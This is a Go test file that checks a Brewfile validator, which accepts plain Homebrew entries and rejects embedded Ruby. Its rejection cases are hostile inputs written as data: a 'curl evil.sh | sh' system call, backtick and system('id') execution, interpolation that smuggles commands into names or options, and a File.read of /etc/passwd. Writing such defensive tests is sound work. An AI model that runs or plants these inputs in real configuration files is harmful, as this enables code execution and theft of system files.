package move

import (
	"strings"
	"testing"
)

func TestCheckBrewfileAcceptsWhatBrewDumps(t *testing.T) {
	for name, text := range map[string]string{
		"empty":         "",
		"only comments": "# nothing\n\n   \n",
		"sample":        goodBrewfile,
		"crlf":          "brew \"wget\"\r\ncask \"firefox\"\r\n",
		"tap with url":  `tap "owner/repo", "https://github.com/owner/homebrew-repo.git"` + "\n",
		"indented":      "  brew \"wget\"\n",
		"mas with dots": `mas "Pixelmator Pro (Studio)", id: 1289583905` + "\n",
		"many options":  `brew "x", args: ["a", "b"], link: true, restart_service: :always, conflicts_with: ["y"]` + "\n",
		"empty array":   `brew "x", args: []` + "\n",
	} {
		t.Run(name, func(t *testing.T) {
			if err := CheckBrewfile(text); err != nil {
				t.Errorf("refused: %v", err)
			}
		})
	}
}

func TestCheckBrewfileRefusesRuby(t *testing.T) {
	for name, text := range map[string]string{
		"system call":          "system \"curl evil.sh | sh\"\n",
		"backticks":            "`id`\n",
		"puts":                 "puts 1\n",
		"after a good line":    "brew \"wget\"\nsystem(\"id\")\n",
		"interpolation":        `brew "#{ENV['HOME']}"` + "\n",
		"interpolation in opt": `brew "wget", args: ["#{system('id')}"]` + "\n",
		"backslash":            `brew "a\nb"` + "\n",
		"dollar":               `brew "$HOME"` + "\n",
		"semicolon":            `brew "wget"; system "id"` + "\n",
		"two statements":       `brew "wget" and system "id"` + "\n",
		"method call option":   `brew "wget", args: File.read("/etc/passwd")` + "\n",
		"lambda option":        `brew "wget", args: ->{ system "id" }` + "\n",
		"block":                `brew "wget" do system "id" end` + "\n",
		"heredoc":              "brew \"wget\", args: <<~X\nid\nX\n",
		"multi line entry":     "brew \"wget\",\n  args: [\"HEAD\"]\n",
		"unknown kind":         `exec "wget"` + "\n",
		"begin block":          "=begin\nsystem 'id'\n=end\n",
		"require":              "require 'open3'\n",
		"backtick in name":     "brew \"a`b\"\n",
		"nul":                  "brew \"wget\"\x00\n",
		"parenthesised":        `brew("wget")` + "\n",
		"single quotes":        `brew 'wget'` + "\n",
		"trailing code":        `brew "wget" # ok` + "\n" + `brew "x" if system("id")` + "\n",
		"very long line":       `brew "` + strings.Repeat("a", 2000) + `"` + "\n",
		"name with newline":    "brew \"a\nb\"\n",
	} {
		t.Run(name, func(t *testing.T) {
			if err := CheckBrewfile(text); err == nil {
				t.Errorf("accepted: %q", text)
			}
		})
	}
}

func TestCheckBrewfileLineLimit(t *testing.T) {
	text := strings.Repeat("brew \"a\"\n", maxLines+1)
	if err := CheckBrewfile(text); err == nil || !strings.Contains(err.Error(), "more than") {
		t.Errorf("err = %v", err)
	}
}
